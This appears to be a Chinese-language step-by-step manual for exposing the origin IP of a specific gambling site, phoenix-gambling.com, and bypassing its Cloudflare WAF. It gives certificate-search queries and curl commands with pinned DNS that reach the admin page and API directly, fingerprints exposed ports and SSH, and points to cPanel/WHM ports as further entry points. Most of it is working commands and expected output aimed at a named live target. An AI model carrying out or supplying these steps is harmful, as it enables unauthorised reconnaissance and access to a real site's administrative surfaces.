# phoenix-gambling.com 源站 IP 暴露与 Cloudflare 绕过（复现手册）

## 前置条件
- 可访问互联网；有证书测绘能力（FOFA 账号，或公开 crt.sh + 任一按证书检索的平台）
- 本机存在 HTTP(S)_PROXY 时必须 --noproxy '*'，并可用 --resolve 固定 DNS；否则请求回到
  Cloudflare 边缘，会误判「源站不可达」或「绕过了但实际没绕过」

## 1. 证书反查定位源站
证书透明度日志里，白标体育子域 `betby.<目标域>` 的 Let's Encrypt 证书同时部署在源站非标端口上。

```
# FOFA 语法
cert="betby.<目标域>"
# 命中：<源站IP>:1337（该端口下发 betby 子域的证书）
# 备选：https://crt.sh/?q=%25.<目标域>&output=json 取证书 → 按证书/序列号反查
```

## 2. 验证是真实源站（核心判据）
```
curl --noproxy '*' -k -v --resolve <目标域>:443:<源站IP> https://<目标域>/ -o /dev/null -D -
```
判据（全部满足才成立）：
- `HTTP/2 200`
- 页面 title 与走 Cloudflare 时完全一致（Phoenix Casino | Crypto Casino & Sportsbook）
- 响应头**没有** `cf-ray`、**没有** `Server: cloudflare`，而是 `Server: nginx/1.28.3 (Ubuntu)`
- 证书 `subject: CN=<目标域>`，LE 签发（2026-10-19 ~ 2027-01-17）

反证：若仍出现 cf-ray / Server: cloudflare，说明 DNS 未固定或被代理接管 → 检查 --noproxy 与 --resolve。

## 3. 后台与 API 面直连可达（WAF 已实质绕过）
```
curl --noproxy '*' -k --resolve <目标域>:443:<源站IP> https://<目标域>/admin
# → HTTP 200, 25235B, title "Phoenix · Admin"（后台门页直出，无访问码/无地区拦截）

curl --noproxy '*' -k --resolve <目标域>:443:<源站IP> https://<目标域>/api/user
# → HTTP 200 {"user":null}
```

## 4. 同机暴露端口与服务指纹
```
# 2053：Betby 白标体育代理（Node/Express SPA，证书与 SNI 不匹配，必须 -k + Host）
curl --noproxy '*' -k -H 'Host: betby.<目标域>' 'https://<源站IP>:2053/'
# → HTTP/2 403 "Missing session token"
curl --noproxy '*' -k -H 'Host: betby.<目标域>' 'https://<源站IP>:2053/?token=test'
# → HTTP/2 200, 7548B, "Betby Sportsbook" SPA
curl --noproxy '*' -k -H 'Host: betby.<目标域>' 'https://<源站IP>:2053/proxy_api'
# → 503 {"error":"access blocked"}（server: CloudFront）

# 22：SSH 指纹
openssl s_client -connect <源站IP>:22 -brief < /dev/null
# → SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.8

# 同时开放/曾观测：22, 1337, 2053, 2083, 2087, 2095, 2096, 8080, 8443, 1314
```

## 5. 附带结论
- `betby.<目标域>` 经 Cloudflare 访问恒返回 525，原因是源站该端口证书 CN 与 SNI/Host 不匹配，
  并非体育子域宕机 → 判断「站点挂了」前先按上面 2053 的写法直连核对。
- 该源站的 2095/2096/2083/2087 属 cPanel/WHM 系端口族，可作为后台/邮箱面进一步探测入口。

## 失败常见原因
1. 忘记 `--noproxy '*'` → 流量经本地代理按 Host 分流回 CF 边缘，看到 cf-ray，误判绕过失败。
2. 未加 `--resolve` / 未改 hosts → 仍解析到 Cloudflare IP。
3. 对 1337/2053 未加 `-k` → 证书与 SNI 不匹配导致 TLS 握手失败，被误读为"端口关闭"。
4. 只在 443 上试 Host 头而不换 IP → CF 会根据 Host 正常回源，看不出源站特征。
